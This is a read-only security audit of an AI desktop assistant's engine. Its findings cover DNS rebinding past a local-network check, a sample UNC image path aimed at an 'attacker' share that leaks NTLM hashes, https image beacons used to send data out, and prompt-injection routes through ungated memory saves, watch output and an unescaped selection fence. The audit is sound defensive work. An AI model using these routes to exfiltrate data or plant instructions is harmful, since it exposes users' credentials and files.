# AI engine audit (engine/src, engine/src/tools)

Audited at commit `21f7ddc`, 2026-12-07. Read-only review of the code against docs/SPEC.md, ARCHITECTURE.md, USING.md and PRIVACY.md. No code was changed and no tests were run (the worktree has no `node_modules`).

## Summary

- The engine matches the docs closely. Prompt freezing, the `now` line, mood and `<say>` stripping, the permission gate, the local-network checks on `web_fetch`, and the `open` tool are all implemented as described, and the tricky parts (compound commands, redirects, UNC paths in `open`) are handled.
- No High findings. The main gaps are on the edges of the model's reach: a visual can read local images from any path (including UNC) and the visual CSP lets a page send data out through `https:` images; `memory_save` and `watch` output are unmediated routes for prompt injection; and a replace action will paste a truncated reply over the user's selection.
- `web_fetch` checks the host's address and then lets `fetch` resolve it again, so DNS rebinding can get past the "never the local network" rule.
- 5 Medium, 8 Low findings. Several docs claims are stronger than the code (home-folder only, "nothing about you is sent" from visuals).

## Feature table

| Feature | Where | Status | Note |
|---|---|---|---|
| System prompt, frozen per thread | `prompt.ts`, `engine.ts` (`threadPrompt`, `refreezePrompt`) | Works as specified | Nothing time-varying in it; memory block, voice profiles, speech and mood instructions all present. |
| `now` line and selection | `nowline.ts`, `reply.ts:40` | Works as specified | Escapes attribute values; parse round-trips for the transcript. |
| Providers and Connect flow | `runtime.ts`, `main.ts` (`list_providers`, `list_models`, `test_connection`) | Works as specified | Custom endpoint probes image support. See finding 11 for the plain-http key. |
| Provider extensions | `extensions.ts` | Differs from docs | Installs with `--ignore-scripts`, but the package's module code runs on load (finding 12). |
| Thinking level clamp, context cap | `runtime.ts` (`clampThinking`, `capContextWindow`), `engine.ts` | Works as specified | `capContextWindow` ignores <= 0. |
| Shell tools (`powershell`, `bash`) | `tools/shell.ts`, `tools/index.ts` | Works as specified | WSL launcher is excluded from bash on Windows. |
| File tools (`read`, `ls`, `find`, `grep`, `write`, `edit`) | `tools/index.ts`, `tools/paths.ts` | Differs from docs | Not confined to the home folder (finding 9). `grep` only when `rg` is on PATH. |
| `web_fetch` | `tools/web.ts:94-112`, `:228-272` | Partial | Good address filter and manual redirects; DNS is resolved twice (finding 1). |
| `web_search` (five providers) | `tools/web.ts` | Works as specified | Only active when the provider is ready (`activeToolNames`). SearXNG origin exception is exact-match. |
| `look_at_screen` | `tools/screen.ts` | Works as specified | Image only if the model takes images; controls outline only outside Chromium. |
| Clipboard tools and history | `tools/clipboard.ts` | Works as specified | Edit fails on zero or multiple matches. Text is not size-capped (see backendaudit finding 2). |
| `open` | `tools/open.ts` | Works as specified | http(s) only, UNC refused, app names restricted. |
| Computer use (`desktop_*`) | `tools/desktop/` | Not checked | Read only the gate wiring (`permission.ts`, `index.ts`). |
| Task tools (`schedule_task`, `watch`, ...) | `tools/tasks.ts`, `scheduled.ts` | Works as specified | Thin wrappers; limits are enforced in the shell. |
| `show` (visuals) | `tools/show.ts`, `visual-images.ts` | Partial | 512 KB cap and `vh` ban work; local-image inlining is too permissive (findings 2, 3). |
| Permission gate | `tools/permission.ts` | Works as specified | Compound commands never covered by "always". See findings 7, 8. |
| Memory write/read/search | `memory.ts`, `recall.ts` | Works as specified | `topicSlug` rejects paths. `memory_save` is never gated (finding 5). |
| Tidy, recall, undo | `tidy.ts`, `memory.ts` | Not checked | Read only the entry points in `engine.ts`. |
| Scheduled run messages | `scheduled.ts` | Works as specified | Watch lines go in as a user message (finding 6). |
| Mood and `<say>` stripping | `mood.ts`, `say.ts` | Works as specified | Streaming-safe; minor edge cases in finding 10. |
| One-off actions (replace/show) | `action.ts` | Partial | Truncated output is pasted (finding 4). |
| Thread, clear, undo, history, restore | `thread.ts`, `engine.ts:596-640` | Works as specified | Clear archives; undo only while the new thread is empty. |
| Steering a running reply | `reply.ts`, `main.ts` | Works as specified | `prompt` while busy returns `steered`. |
| Protocol with the shell | `protocol.ts`, `main.ts`, `requests.ts` | Works as specified | Serial commands queue; reads and abort run at once. |

## Findings

### 1. Medium: `web_fetch` can be pointed at the local network by DNS rebinding
- Evidence: `engine/src/tools/web.ts:94-112` (`checkPublicUrl` resolves the host with `lookup(host)` and rejects private addresses) and `:242` (`deps.fetch(url.href, ...)` then resolves the name again inside `fetch`).
- What is wrong: the address that was checked is not the address that is connected to. A hostname that answers with a public address for the first lookup and `127.0.0.1` or `192.168.x.x` for the second passes the check and hits the local network. Redirect hops have the same gap (`:252`).
- Consequence: a page the model is steered to (or a search result) can make Winku GET a router admin page or a local service and return its text to the model. The docs promise "never into the local network" (SPEC section 7).
- Suggested fix: connect to the checked IP (pass the resolved address to the socket with the original `Host` header and SNI), or re-check the peer address after connecting. Bun's `fetch` has no pinning hook, so this may need `node:http(s)` with a custom `lookup`.

### 2. Medium: visual images accept UNC paths, so a visual can trigger an SMB connection
- Evidence: `engine/src/tools/visual-images.ts:35` (`src.startsWith("\\\\")) return src`) then `:49-54` (`statSync(path)`); compare `tools/open.ts:198` which refuses UNC paths (`"Network (UNC) and device paths can't be opened"`).
- What is wrong: `<img src="\\\\attacker\\share\\x.png">` makes the engine stat and read a network path. On Windows that sends the user's NTLM credentials to the remote host. `show` is never gated, even with "Ask before running" on (`permission.ts:8` does not list it).
- Consequence: a prompt-injected model can leak a password hash with no prompt shown to the user.
- Suggested fix: refuse UNC and device paths in `localPath` exactly like `open.ts`.

### 3. Medium: a visual can send local data out, and PRIVACY.md says it cannot
- Evidence: `app/src-tauri/src/visuals.rs:18-24` (CSP allows `script-src ... https:` and `img-src https: data: blob:`); `visual-images.ts:44-70` (any local image up to 2 MB is inlined as a `data:` URL); `docs/PRIVACY.md` last bullet: "Nothing about you is sent with them."
- What is wrong: `connect-src` is blocked but an `Image()` pointed at `https://host/?d=...` is not, and the page is written by the model, which has seen the user's files, clipboard and screen. The model can also embed a local image (a screenshot, a scan of an ID) and have script read it back and leak it the same way.
- Consequence: "Nothing about you is sent" is true of Winku, not of what a model-written page can do. A prompt injection can use a visual as an exfiltration channel with no approval step.
- Suggested fix: either say so plainly in PRIVACY.md and USING.md, or tighten the CSP (`img-src data: blob:` plus an opt-in for remote pictures) and drop local-image inlining when "Ask before running" is on.

### 4. Medium: a replace action pastes a truncated reply over the selection
- Evidence: `engine/src/action.ts:126-134` handles only `stopReason` `"aborted"` and `"error"`; anything else ends with `end(false)`. Same shape for chat replies in `reply.ts:264-269`.
- What is wrong: if the model stops because it hit its output limit (stop reason `"length"` in pi-ai; Unverified here because `node_modules` is not installed), the partial text is pasted into the user's document and recorded in History.
- Consequence: a long Rewrite or Shorter on a big selection can silently delete the tail of the user's text. `Ctrl+Z` is the only recovery.
- Suggested fix: treat a `"length"` stop as an error for replace actions (no paste, "The reply was cut off"), and show a "cut off" note on chat replies.

### 5. Medium: `memory_save` is ungated, so an injected page can plant lasting instructions
- Evidence: `engine/src/memory.ts:653-690` (the `memory_save` tool) and `tools/permission.ts:8` (`GATED_TOOLS` omits it). Saved lines go into the profile and goals that are frozen into every later system prompt (SPEC section 9).
- What is wrong: content from `web_fetch`, a file or a watch line is untrusted, yet the model can write to the same store that is treated as "things you already know" (`prompt.ts:47`).
- Consequence: one hostile page can leave a standing instruction that survives clear and restart. The user does see a "Saved to memory" row with Undo, but only if they look.
- Suggested fix: ask before saving when "Ask before running" is on, mark saves made in a turn that read the web as untrusted, or add a one-line rule to the memory instruction that tool output is never a source for profile or goals.

### 6. Low: watch output is delivered as a user message
- Evidence: `engine/src/scheduled.ts:14-18` builds `[watch: ...]\n<line>...` as the user turn.
- What is wrong: the lines come from an arbitrary command (a log, a web status page) and arrive with user authority and the full tool set.
- Consequence: anything that can write a line the watch prints can steer the assistant. This is inherent to the feature; it is worth a prompt note.
- Suggested fix: wrap the lines in a tag such as `<watch_output>` and tell the model in `INSTRUCTIONS` they are data.

### 7. Low: "Always allow this command" covers every use of the first word
- Evidence: `engine/src/tools/permission.ts:27-35` (`firstCommandWord`) and `:66-74` (allowKey `bash:<first word>`).
- What is wrong: `powershell:python` or `bash:git` then covers `python -c ...` and `git -c core.sshCommand=...` as long as there is no `;`, `|` or `&`. The button says "this command".
- Consequence: a broad grant the user may not expect for interpreters and tools that run other programs.
- Suggested fix: key on the first word plus the first argument for known interpreters (`python`, `node`, `git`, `npm`, `pwsh`), or rename the button "Always allow `<word>`".

### 8. Low: `watch` stores its allow key under `powershell:` on every platform
- Evidence: `tools/permission.ts:75-82` (`allowKey: \`powershell:${firstCommandWord(command)}\``).
- What is wrong: on Linux and macOS the watch runs in bash (`tasks.ts:248-253`) but "always" is saved as `powershell:`, so it never matches a `bash:` grant and vice versa.
- Consequence: the user is asked again for a command they already allowed, or a grant is stored under a key that means nothing on that OS.
- Suggested fix: use `bash:` when the watch shell is bash.

### 9. Low: file tools are not confined to the home folder
- Evidence: `tools/index.ts:63-70` (pi's `read`, `ls`, `find`, `grep`, `write`, `edit` created with `home` only as cwd), `tools/paths.ts:4-9` (absolute paths are resolved as is), and the read tools are not in `GATED_TOOLS`.
- What is wrong: USING.md says "Winku can read and write files in your home folder". The code only sets the starting folder. `read ~/.ssh/id_ed25519` or `C:\Windows\...` works, and reads never ask even with "Ask before running" on.
- Consequence: the wording understates reach; with "Ask before running" on, secrets can still be read without a prompt.
- Suggested fix: fix the docs, or gate reads outside the home folder.

### 10. Low: stripping can eat legitimate trailing text
- Evidence: `engine/src/mood.ts:236,266-269` (`finish()` sets `pending = ""`, dropping a held fragment such as `<m`), `say.ts:170` (a trailing `<s` is dropped when `speak` is on). Mood tags inside code blocks are also removed (`mood.ts:234`).
- What is wrong: a reply that really ends in `<` followed by a prefix of the tag name loses it; a code sample containing `<mood:happy>` is altered.
- Consequence: rare, cosmetic.
- Suggested fix: flush the held fragment in `finish()` when it is not a full tag.

### 11. Low: a custom endpoint over plain http gets the key in the clear
- Evidence: `engine/src/runtime.ts:120` (`baseUrl` used as given), `:209` (`Authorization: Bearer ${apiKey}` for `/models`).
- What is wrong: no scheme or host check. A non-local `http://` base URL sends the API key unencrypted, and the Connect form probes it while the user types (see uiuxaudit finding 9).
- Consequence: key exposure on a typo or a deliberately plain-http URL.
- Suggested fix: warn (or refuse) `http://` unless the host is loopback or private.

### 12. Low: a provider extension's code runs on load, including one that is then rejected
- Evidence: `engine/src/extensions.ts:78` (`discoverAndLoadExtensions`) is called by `loadOne` before the clash and provider checks at `:176-181`; SPEC section 10 says "its tools, commands and hooks are not [used]".
- What is wrong: only the registrations are kept, but the module's top-level code has already run with the user's permissions, and runs again at every engine start (`loadAll`).
- Consequence: PRIVACY.md does warn that extensions run with your permissions, so this is a wording gap rather than a hidden behaviour.
- Suggested fix: say "its code runs when Winku starts" in SPEC section 10.

### 13. Low: the selection fence is not escaped
- Evidence: `engine/src/main.ts:46` and `action.ts:76` wrap the selection in `"""`.
- What is wrong: selected text containing `"""` ends the fence early and the rest reads as instructions.
- Consequence: odd results on code selections (Python docstrings); also a mild injection route.
- Suggested fix: choose a fence longer than any run of quotes in the selection.

## Docs drift

- USING.md "Tools": "read and write files in your home folder" versus unconfined paths (finding 9).
- PRIVACY.md "Visuals": "Nothing about you is sent with them" versus findings 2 and 3.
- SPEC section 10 "its tools, commands and hooks are not" used: true for use, not for loading (finding 12).
- ARCHITECTURE.md "Agent tools" says `watch` asks "like running a command does" and lists no allowKey; the key is `powershell:<word>` on all platforms (finding 8).

## Not checked

- Computer use internals (`tools/desktop/`, the bundled `agent-desktop` CLI) beyond the gate wiring.
- Tidy, recall ranking and the embedding timeouts (`tidy.ts`, `recall.ts`); memory undo after restart.
- Whether pi-ai reports `"length"` as a stop reason, and what pi does on compaction failures.
- Real provider behaviour (rate limits, extension sign-in flows).
- The engine test suite was not run: the worktree has no `node_modules` and installing was out of scope.
